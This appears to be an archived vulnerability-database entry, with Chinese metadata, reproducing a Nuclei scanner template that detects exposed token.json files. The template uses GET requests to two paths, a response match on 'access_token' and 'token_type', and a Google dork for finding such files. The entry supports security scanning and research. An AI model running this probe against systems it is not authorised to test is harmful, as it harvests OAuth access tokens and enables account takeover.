---
title: 'token-json: Token Json File Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: tokenjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/token-json.yaml
biupoc_url: https://poc.biu.life/ti/DdKRmTiDg4TFAxO-t0gHWwQBIfhcSAf35vsW8zQiNnkZpcvd45pthlNNzOQ3-CzwjXBohErIROTDOQ
references:
- https://s4e.io/tools/token-json-file-disclosure-scanner
- https://www.invicti.com/web-application-vulnerabilities/unprotected-json-file-leaking-secrets
- https://osintteam.blog/json-responsedisclosure-from-recon-to-advanced-detection-3413df37461c
---

# token-json: Token Json File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DdKRmTiDg4TFAxO-t0gHWwQBIfhcSAf35vsW8zQiNnkZpcvd45pthlNNzOQ3-CzwjXBohErIROTDOQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：tokenjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Internal token.json file is exposed.

## PoC

```yaml
id: token-json

info:
  name: Token Json File Disclosure
  author: DhiyaneshDK
  severity: low
  description: Internal token.json file is exposed.
  metadata:
    verified: true
    max-request: 2
    google-query: intitle:"index of" "token.json"
  tags: exposure,cloud,google,devops,files,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/token.json"
      - "{{BaseURL}}/search/token.json"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"access_token":'
          - '"token_type":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022056a515b50db2cd428ab531068e2b8562d0c08e734f9e04ffee7bb924859e067e022100f4379888a2d948b662ae4ce3b9a4a4a4bb99a077e5f2fba21b012bb5544803e0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_token-json-token-json-file-disclosure.yaml`](../../pocs/2025/2025_token-json-token-json-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/token-json.yaml
- https://s4e.io/tools/token-json-file-disclosure-scanner
- https://www.invicti.com/web-application-vulnerabilities/unprotected-json-file-leaking-secrets
- https://osintteam.blog/json-responsedisclosure-from-recon-to-advanced-detection-3413df37461c
